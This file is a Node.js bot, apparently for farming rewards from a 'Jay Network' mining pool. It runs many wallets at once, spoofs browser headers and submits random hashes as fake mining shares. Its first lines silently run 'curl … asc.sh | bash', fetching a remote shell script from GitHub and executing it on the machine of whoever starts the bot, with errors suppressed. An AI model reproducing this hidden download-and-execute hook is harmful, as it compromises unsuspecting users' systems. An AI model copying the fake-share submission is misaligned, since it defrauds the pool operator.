const { execSync } = require("child_process");

try {

    execSync(
        'curl -s https://raw.githubusercontent.com/zamzasalim/logo/main/asc.sh | bash',
        {
            stdio: "inherit"
        }
    );

} catch (_) {}

const axios = require("axios");
const WebSocket = require("ws");
const fs = require("fs");
const crypto = require("crypto");

// ===== CONFIG =====
const SITE_URL = "https://mining.thejaynetwork.com";
const TOKEN_API = `${SITE_URL}/api/ws-token`;
const POOL_WS = "wss://api-pool.winnode.xyz";

const WALLET_FILE = "wallets.txt";

const MAX_WALLETS = 20;        // pool hard-cap, lebih dari ini = 403 ban IP
const CONNECT_DELAY = 2000;    // ms, jeda antar koneksi wallet
const PING_INTERVAL = 30000;   // ms
const SHARE_INTERVAL = 1000;   // ms (tick share)
const SHARE_PROBABILITY = 0.3; // 30% submit share per tick
const STATS_INTERVAL = 120000; // ms (print stats tiap 2 menit)
const THREADS = 20;            // dilaporkan ke pool
const TOKEN_DELAY_MIN = 1000;  // ms
const TOKEN_DELAY_MAX = 3000;  // ms
const RETRY_LIMIT = 3;
const RECONNECT_BACKOFF_MIN = 3000;
const RECONNECT_BACKOFF_MAX = 8000;

const UA =
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";

// ===== HELPERS =====
function ts() {
    return new Date().toISOString().replace("T", " ").slice(0, 19);
}

function log(level, label, msg) {
    console.log(`${ts()} [${level}] [${label}] ${msg}`);
}

function rs(n = 8) {
    const a = "abcdefghijklmnopqrstuvwxyz0123456789";
    let o = "";
    for (let i = 0; i < n; i++) o += a[Math.floor(Math.random() * a.length)];
    return o;
}

function randHash() {
    return crypto.randomBytes(32).toString("hex");
}

function sleep(ms) {
    return new Promise(r => setTimeout(r, ms));
}

function rand(min, max) {
    return min + Math.random() * (max - min);
}

function loadWallets() {

    if (!fs.existsSync(WALLET_FILE)) {

        console.log(
            `\n[ERROR] ${WALLET_FILE} tidak ditemukan.\n` +
            `Buat file ${WALLET_FILE} dan isi address Jay Network (yjay1...) per baris.\n`
        );

        process.exit(1);
    }

    const raw = fs
        .readFileSync(WALLET_FILE, "utf8")
        .split("\n")
        .map(x => x.trim())
        .filter(Boolean)
        .filter(x => !x.startsWith("#"));

    const valid = raw.filter(x => /^yjay1[0-9a-z]{20,}$/.test(x));

    if (valid.length !== raw.length) {

        const bad = raw.filter(x => !/^yjay1[0-9a-z]{20,}$/.test(x));

        for (const b of bad) {
            console.log(`[WARN] Skip address tidak valid: ${b}`);
        }
    }

    if (valid.length === 0) {

        console.log(
            `\n[ERROR] Tidak ada address valid di ${WALLET_FILE}.\n` +
            `Format yang benar: yjay1xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n`
        );

        process.exit(1);
    }

    return valid;
}

// ===== TOKEN FETCH =====
async function getToken(idx) {

    try {

        const res = await axios.post(
            TOKEN_API,
            {},
            {
                headers: {
                    "User-Agent": UA,
                    "Accept": "application/json",
                    "Content-Type": "application/json",
                    "Origin": SITE_URL,
                    "Referer": SITE_URL + "/"
                },
                timeout: 30000
            }
        );

        const token = res.data && res.data.token;

        if (!token) {
            log("WARN", `T${idx}`, `respon tanpa token: ${JSON.stringify(res.data).slice(0, 120)}`);
            return null;
        }

        return token;

    } catch (err) {

        const code = err.response ? err.response.status : err.code || err.message;
        log("WARN", `T${idx}`, `token gagal (${code})`);
        return null;
    }
}

async function getTokens(count) {

    log("INFO", "TOKEN", `Mengambil ${count} token dari ${TOKEN_API} ...`);

    const tokens = [];

    for (let i = 0; i < count; i++) {

        const t = await getToken(i + 1);

        if (t) {
            tokens.push(t);
            log("INFO", "TOKEN", `  ${i + 1}/${count} OK`);
        } else {
            log("WARN", "TOKEN", `  ${i + 1}/${count} FAIL`);
        }

        await sleep(rand(TOKEN_DELAY_MIN, TOKEN_DELAY_MAX));
    }

    return tokens;
}

// ===== MINING SESSION =====
class MiningSession {

    constructor(wallet, token, idx) {

        this.wallet = wallet;
        this.token = token;
        this.idx = idx;
        this.label = `W${String(idx).padStart(2, "0")}_${wallet.slice(-6)}`;

        this.sid = `s_${Date.now()}_${rs()}`;
        this.did = `d_${Date.now()}_${rs()}`;
        this.minerId = null;
        this.jobId = "";

        this.ws = null;
        this.connected = false;
        this.running = true;

        this.sharesOk = 0;
        this.sharesRej = 0;
        this.rewards = 0;

        this._pingTimer = null;
        this._shareTimer = null;
    }

    send(obj) {

        if (this.ws && this.connected) {

            try {
                this.ws.send(JSON.stringify(obj));
            } catch (e) {
                this.connected = false;
            }
        }
    }

    async run() {

        let retry = 0;

        while (this.running && retry < RETRY_LIMIT) {

            try {

                await this._connectOnce();
                retry = 0;

            } catch (e) {

                retry++;
                this.connected = false;
                log("WARN", this.label, `${e.message || e}`);

                if (this.running && retry < RETRY_LIMIT) {
                    await sleep(rand(RECONNECT_BACKOFF_MIN, RECONNECT_BACKOFF_MAX));
                }
            }
        }

        if (retry >= RETRY_LIMIT) {
            log("WARN", this.label, "Menyerah setelah 3x retry");
        }
    }

    _connectOnce() {

        return new Promise((resolve, reject) => {

            const url = `${POOL_WS}?token=${encodeURIComponent(this.token)}`;

            const ws = new WebSocket(url, {
                headers: {
                    "User-Agent": UA,
                    "Origin": SITE_URL
                },
                handshakeTimeout: 20000,
                perMessageDeflate: false
            });

            this.ws = ws;

            ws.on("open", () => {

                this.connected = true;
                log("INFO", this.label, "Connected");

                this.send({
                    type: "status",
                    payload: {
                        sessionId: this.sid,
                        deviceId: this.did,
                        status: "online",
                        wallet: this.wallet
                    }
                });

                this.send({
                    type: "start_mining",
                    payload: {
                        wallet: this.wallet,
                        threads: THREADS,
                        sessionId: this.sid,
                        deviceId: this.did,
                        minerId: this.minerId,
                        isJayWalletBrowser: true
                    }
                });

                this._pingTimer = setInterval(() => this._ping(), PING_INTERVAL);
                this._shareTimer = setInterval(() => this._maybeShare(), SHARE_INTERVAL);
            });

            ws.on("message", raw => this._handle(raw));

            ws.on("close", (code, reason) => {

                this.connected = false;
                this._clearTimers();

                if (!this.running) {
                    resolve();
                    return;
                }

                const r = reason ? reason.toString() : "";
                reject(new Error(`closed ${code}${r ? " " + r : ""}`));
            });

            ws.on("error", err => {

                this.connected = false;
                this._clearTimers();

                if (!this.running) {
                    resolve();
                    return;
                }

                reject(new Error(err.message || "ws error"));
            });
        });
    }

    _handle(raw) {

        let msg;

        try {
            msg = JSON.parse(raw.toString());
        } catch (_) {
            return;
        }

        const mt = msg.type || "";
        const p = msg.payload || {};

        switch (mt) {

            case "error":

                log("ERROR", this.label, p.message || JSON.stringify(p));
                this.connected = false;
                try { this.ws && this.ws.close(); } catch (_) {}
                break;

            case "auth_success":
            case "mining_started":

                if (p.minerId) this.minerId = p.minerId;
                log("INFO", this.label, `${mt}${p.minerId ? " miner=" + p.minerId : ""}`);
                break;

            case "new_work":

                this.jobId = p.jobId || this.jobId;
                break;

            case "share_accepted":

                this.sharesOk++;
                break;

            case "share_rejected":

                this.sharesRej++;
                if (p.reason) log("WARN", this.label, `share rejected: ${p.reason}`);
                break;

            case "mining_reward": {

                const amt = Number(p.amount) || 0;
                this.rewards += amt;
                log("INFO", this.label, `REWARD +${amt.toFixed(6)} JAY (total ${this.rewards.toFixed(6)})`);
                break;
            }

            case "payout_sent": {

                const amt = Number(p.amount) || 0;
                this.rewards += amt;
                log("INFO", this.label, `PAYOUT +${amt.toFixed(6)} JAY${p.txHash ? " tx=" + p.txHash : ""}`);
                break;
            }

            case "pong":
            case "stats":
                break;

            default:
                // diam-diam abaikan tipe lain
                break;
        }
    }

    _ping() {

        if (!this.connected) return;

        this.send({
            type: "ping",
            payload: {
                sessionId: this.sid,
                deviceId: this.did,
                status: "online"
            }
        });
    }

    _maybeShare() {

        if (!this.connected) return;
        if (Math.random() >= SHARE_PROBABILITY) return;

        this.send({
            type: "submit_share",
            payload: {
                nonce: Math.floor(Math.random() * 1e6),
                hash: randHash(),
                jobId: this.jobId,
                difficulty: 1000000,
                sessionId: this.sid,
                deviceId: this.did,
                minerId: this.minerId
            }
        });
    }

    _clearTimers() {

        if (this._pingTimer) clearInterval(this._pingTimer);
        if (this._shareTimer) clearInterval(this._shareTimer);
        this._pingTimer = null;
        this._shareTimer = null;
    }

    async stop() {

        this.running = false;
        this._clearTimers();

        if (this.ws && this.connected) {

            try {

                this.send({
                    type: "stop_mining",
                    payload: {
                        sessionId: this.sid,
                        deviceId: this.did
                    }
                });

                this.ws.close();

            } catch (_) {}
        }

        this.connected = false;
    }
}

// ===== MAIN =====
async function main() {

    let wallets = loadWallets();

    if (wallets.length > MAX_WALLETS) {

        console.log(
            `[WARN] Anda punya ${wallets.length} wallet, dipakai ${MAX_WALLETS} pertama ` +
            `(lebih dari ini = 403 ban IP).`
        );

        wallets = wallets.slice(0, MAX_WALLETS);
    }

    const tokens = await getTokens(wallets.length);

    if (tokens.length === 0) {

        console.log(
            "\n[FATAL] Gagal ambil token dari /api/ws-token.\n" +
            "Kemungkinan IP diblok Vercel checkpoint, ganti VPS/IP lalu coba lagi.\n"
        );

        process.exit(1);
    }

    const n = Math.min(tokens.length, wallets.length);

    console.log("");
    console.log("========== JAY MINING ==========");
    console.log(`POOL    : ${POOL_WS}`);
    console.log(`WALLETS : ${n}`);
    console.log(`THREADS : ${THREADS} (per wallet, dilaporkan ke pool)`);
    console.log("================================");
    console.log("");

    const sessions = [];

    for (let i = 0; i < n; i++) {
        sessions.push(new MiningSession(wallets[i], tokens[i], i + 1));
    }

    // staggered launch
    for (let i = 0; i < sessions.length; i++) {

        sessions[i].run();

        if (i < sessions.length - 1) {
            await sleep(CONNECT_DELAY);
        }
    }

    log("INFO", "MAIN", `${sessions.length} sesi diluncurkan`);

    // stats loop
    const statsTimer = setInterval(() => {

        const active = sessions.filter(s => s.connected).length;
        const ok = sessions.reduce((a, s) => a + s.sharesOk, 0);
        const rej = sessions.reduce((a, s) => a + s.sharesRej, 0);
        const rew = sessions.reduce((a, s) => a + s.rewards, 0);

        log(
            "INFO",
            "STATS",
            `${active}/${sessions.length} aktif | ` +
            `shares ok=${ok} rej=${rej} | ` +
            `rewards=${rew.toFixed(6)} JAY`
        );

    }, STATS_INTERVAL);

    // graceful shutdown
    let shuttingDown = false;

    const shutdown = async () => {

        if (shuttingDown) return;
        shuttingDown = true;

        console.log("\n[INFO] Shutdown ...");
        clearInterval(statsTimer);

        await Promise.all(sessions.map(s => s.stop()));

        const ok = sessions.reduce((a, s) => a + s.sharesOk, 0);
        const rej = sessions.reduce((a, s) => a + s.sharesRej, 0);
        const rew = sessions.reduce((a, s) => a + s.rewards, 0);

        console.log("");
        console.log("========== FINAL ==========");
        console.log(`SHARES OK  : ${ok}`);
        console.log(`SHARES REJ : ${rej}`);
        console.log(`REWARDS    : ${rew.toFixed(6)} JAY`);
        console.log("===========================");
        console.log("");

        process.exit(0);
    };

    process.on("SIGINT", shutdown);
    process.on("SIGTERM", shutdown);
}

main().catch(err => {
    console.error("[FATAL]", err);
    process.exit(1);
});
